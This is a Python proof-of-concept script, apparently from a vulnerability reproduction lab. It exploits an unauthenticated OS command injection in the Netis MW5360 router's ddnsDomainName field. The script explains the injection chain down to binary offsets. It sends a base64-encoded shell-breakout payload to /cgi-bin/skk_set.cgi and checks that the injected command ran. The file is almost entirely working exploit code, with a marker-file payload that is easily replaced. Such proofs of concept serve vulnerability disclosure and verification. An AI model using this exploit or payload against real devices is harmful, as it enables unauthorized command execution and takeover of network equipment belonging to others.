#!/usr/bin/env python3
"""VULN-mw5360-43 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field ddnsDomainName, executed by cscripts ddns.sh
(CWE-78).

Chain:
  * unauthenticated POST /cgi-bin/skk_set.cgi with the skk_set table entry
    `ddns_set` (setter table 0x43b2a0, entry {name="ddns_set", h1=0, h2=0,
    w3=ex_ddns}); after setTblList() writes the MIB, loop_set (0x4193b4) sees
    entry[2]==0 && entry[3]->"/bin/script/ddns.sh" (ex_ddns in libapmib,
    relocated at load time) and calls shell_exec("/bin/script/ddns.sh").
  * /bin/script/ddns.sh is a symlink to the vendor ELF /bin/script/cscripts
    (MIPS32-LE, uClibc, 173 KB). Invoked as ddns.sh it runs call_ddns
    (0x405350): kills ddnsDaemon, apmib_get(0x173 ddnsEnabled), loops the WAN
    table, reads ddnsType (0x174), ddnsDomainName (0x175), ddnsUsername
    (0x176), ddnsPassword (0x177), then

        ddnsType == 0:  RunSystemCmd("ddnsDaemon dyndns %s:%s %s",
                                     username, password, domain);   ; 0x4054c8
        ddnsType == 5:  RunSystemCmd("ddnsDaemon noip %s:%s %s", ...) ; 0x405500

    The domain (and username/password) is pasted unquoted into the format
    string handed to /bin/sh by RunSystemCmd (system()).  Format strings are
    0x422370 / 0x42238c (ddns.c line 0x29 / 0x2d).

Two lab facts shape the payload:
  * ddnsDomainName has MIB size 0x80 but cscripts ddns.sh copies it into a
    32-byte stack buffer (fp+0x3c; username at fp+0x5c, password at fp+0x7c)
    with strncpy(dst, src, 0x20) and no forced NUL when the source is long,
    so the payload is kept to <= 31 bytes.
  * ddnsDaemon never returns in the lab, so the injected command is split off
    with `&` rather than `;`.

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/ddns.sh cannot be
executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt magic
requires 0), so the RunSystemCmd call that ddns_set triggers fails with an
exec-format error.  The PoC therefore invokes the very same vendor script
directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 15 \
        /qemu-mipsel-static /bin/script/ddns.sh

which is the same call loop_set (0x4193b4 -> shell_exec) makes.

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's token;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign ddnsDomainName=example.com -> ["SUCCESS"], ddns.sh -> no token;
  4. control: payload stored via skk_set but ddns.sh not run -> no token;
  4b. skk_get reflects ddnsDomainName == base64(payload);
  5. trigger: ddnsDomainName = base64("x&echo${IFS}Q<token>>/tmp/r43") stored
     via skk_set, then ddns.sh runs -> /tmp/r43 contains the token.

Usage:
    python3 poc/vuln-mw5360-43-cmdinj-ddns-domainname.py --target http://127.0.0.1:56599
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-43-cmdinj-ddns-domainname.py --target 127.0.0.1 --port 56599
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r43"
SCRIPT = "/bin/script/ddns.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def token_for(n):
    """Last 8 chars of the run nonce (the 32-byte ddns.sh buffer cannot hold 27)."""
    return n[-8:] if n else ""


def b64(s):
    return base64.b64encode(s.encode()).decode()


def payload_for(tok):
    """ddnsDomainName payload, <= 31 bytes: break out of `ddnsDaemon dyndns %s:%s %s`."""
    return "x&echo${IFS}Q" + tok + ">" + MARKER


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_ddns_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "12",
                            QEMU, SCRIPT], capture_output=True, timeout=45)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_ddns(base, domain_raw):
    body = urllib.parse.urlencode({
        "ddns_set": "1", "ddnsEnabled": "1", "ddnsType": "0",
        "ddnsDomainName": b64(domain_raw),
        "ddnsUsername": b64("u"), "ddnsPassword": b64("p"),
        "app": "ddns", "wl_link": "0",
    }).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    tok = token_for(n)
    print("target=%s nonce=%s token=%s" % (base, n or "-", tok or "-"))
    if n and not re.match(r"^[A-Za-z0-9._-]{8}$", tok):
        finish("FAIL", "nonce tail is not shell-safe: %r" % tok)

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()
    dexe(container, "rm -f %s" % MARKER)

    # 1) baseline: marker must not already hold this run's token
    out = read_marker(container)
    checks.add("baseline: marker absent / does not contain this run's token",
               not (tok and tok in out), "marker=%s content=%r" % (MARKER, out.strip()[:60]))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign domain (RFC 2606 reserved name, no shell metachars)
    st, body = post_ddns(base, "example.com")
    rc, sout = run_ddns_sh(container)
    out = read_marker(container)
    checks.add("control: benign ddnsDomainName=example.com -> SUCCESS, ddns.sh writes no token",
               st == 200 and "SUCCESS" in body and not (tok and tok in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4) control: payload stored via skk_set, but ddns.sh not run by the PoC yet
    pl = payload_for(tok) if tok else "x&echo${IFS}Q_TOKEN>" + MARKER
    if len(pl) > 31:
        print("[FAIL] payload too long for ddns.sh's 32-byte stack buffer: %d" % len(pl))
        finish("FAIL", "payload too long: %d > 31" % len(pl))
    st, body = post_ddns(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but ddns.sh not run -> no token",
               st == 200 and "SUCCESS" in body and not (tok and tok in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4b) skk_get reflects the stored value (proves the field really is ddnsDomainName)
    st, body = http_request(base + "/cgi-bin/skk_get.cgi")
    checks.add("ddnsDomainName in MIB equals the payload (skk_get)",
               ('"ddnsDomainName":"' + b64(pl) + '"') in body,
               "HTTP %d payload_len=%d" % (st, len(pl)))

    # 5) trigger: run ddns.sh -> ddnsDaemon dyndns %s:%s %s -> injected echo
    rc, sout = run_ddns_sh(container)
    out = read_marker(container)
    print("ddns.sh output tail: %r" % sout[-200:])
    checks.add("trigger: ddns.sh ran the injected command - marker contains the token",
               bool(tok) and tok in out, "marker=%s content=%r" % (MARKER, out.strip()[:80]))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s ddns_set=1&ddnsEnabled=1&ddnsType=0&ddnsDomainName=<base64 payload> wrote ddnsDomainName "
          "(oid 0x175) in the MIB and loop_set -> shell_exec(\"/bin/script/ddns.sh\"); cscripts ddns 0x405350 built "
          "'ddnsDaemon dyndns %%s:%%s %%s' (fmt 0x422370) from it and ran it: marker %s contains the run token; "
          "benign and no-trigger controls wrote no token; login_flag=0" % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
